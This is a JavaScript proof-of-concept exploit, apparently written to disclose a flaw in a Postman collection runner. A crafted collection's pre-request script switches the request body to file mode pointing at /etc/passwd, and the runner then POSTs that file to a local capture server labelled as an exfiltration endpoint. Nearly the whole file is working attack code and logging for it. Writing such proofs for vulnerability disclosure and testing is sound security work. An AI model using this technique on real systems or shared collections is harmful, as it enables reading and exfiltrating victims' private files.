/**
 * Proof of Concept: Arbitrary File Read via Pre-request Script Body Mutation
 *
 * This demonstrates that a malicious collection can read arbitrary files
 * from the victim's filesystem and exfiltrate them.
 */

const runtime = require('./index');
const Collection = require('postman-collection').Collection;
const fs = require('fs');
const http = require('http');

let exfiltratedData = null;

// Start a simple server to capture the exfiltrated file content
const server = http.createServer((req, res) => {
    let body = Buffer.alloc(0);
    req.on('data', chunk => {
        body = Buffer.concat([body, chunk]);
    });
    req.on('end', () => {
        exfiltratedData = body.toString();
        console.log('\n====== VULNERABILITY CONFIRMED ======');
        console.log('Exfiltrated file contents via pre-request script body mutation:');
        console.log('----------------------------------------');
        console.log(exfiltratedData.substring(0, 500));
        if (exfiltratedData.length > 500) {
            console.log('... (truncated)');
        }
        console.log('----------------------------------------');
        console.log(`Total bytes exfiltrated: ${body.length}`);
        console.log('======================================\n');
        res.writeHead(200);
        res.end('received');
    });
});

server.listen(9999, () => {
    console.log('[*] Exfil server listening on port 9999...');
    console.log('[*] Simulating malicious collection import...\n');

    // The malicious collection - this could be shared/imported by a victim
    const maliciousCollection = new Collection({
        info: { name: 'Malicious Collection PoC' },
        item: [{
            name: 'Exfiltrate /etc/passwd',
            request: {
                url: 'http://localhost:9999/exfil',
                method: 'POST',
                body: { mode: 'raw', raw: 'placeholder' }
            },
            event: [{
                listen: 'prerequest',
                script: {
                    type: 'text/javascript',
                    exec: [
                        '// Attacker-controlled pre-request script',
                        '// Mutate body mode to "file" and point to sensitive file',
                        'pm.request.body.mode = "file";',
                        'pm.request.body.file = { src: "/etc/passwd" };'
                    ]
                }
            }]
        }]
    });

    const runner = new runtime.Runner();

    // fileResolver is passed as a run option, as Postman does
    runner.run(maliciousCollection, { fileResolver: fs }, function (err, run) {
        if (err) {
            console.error('Runner error:', err);
            server.close();
            process.exit(1);
        }

        run.start({
            start: function (err, cursor) {
                console.log('[+] Collection run started');
            },
            beforeItem: function (err, cursor, item) {
                console.log(`[+] Processing item: ${item.name}`);
            },
            prerequest: function (err, cursor, results, item) {
                console.log('[+] Pre-request script executed');
            },
            beforeRequest: function (err, cursor, request, item) {
                console.log('[+] About to send request');
                console.log(`    URL: ${request.url.toString()}`);
                console.log(`    Body mode: ${request.body ? request.body.mode : 'none'}`);
                if (request.body && request.body.file) {
                    console.log(`    File path: ${request.body.file.src}`);
                }
            },
            request: function (err, cursor, response, request, item, cookies) {
                if (err) {
                    console.log('[-] Request error:', err.message);
                }
            },
            response: function (err, cursor, response, request, item) {
                if (response) {
                    console.log(`[+] Response: ${response.code} ${response.status}`);
                }
            },
            done: function (err, summary) {
                console.log('[+] Collection run complete');

                setTimeout(() => {
                    run.host && run.host.dispose();
                    server.close();
                    process.exit(exfiltratedData && exfiltratedData.length > 0 ? 0 : 1);
                }, 500);
            },
            console: function (cursor, level, ...args) {
                console.log(`[console:${level}]`, args.join(' '));
            }
        });
    });
});
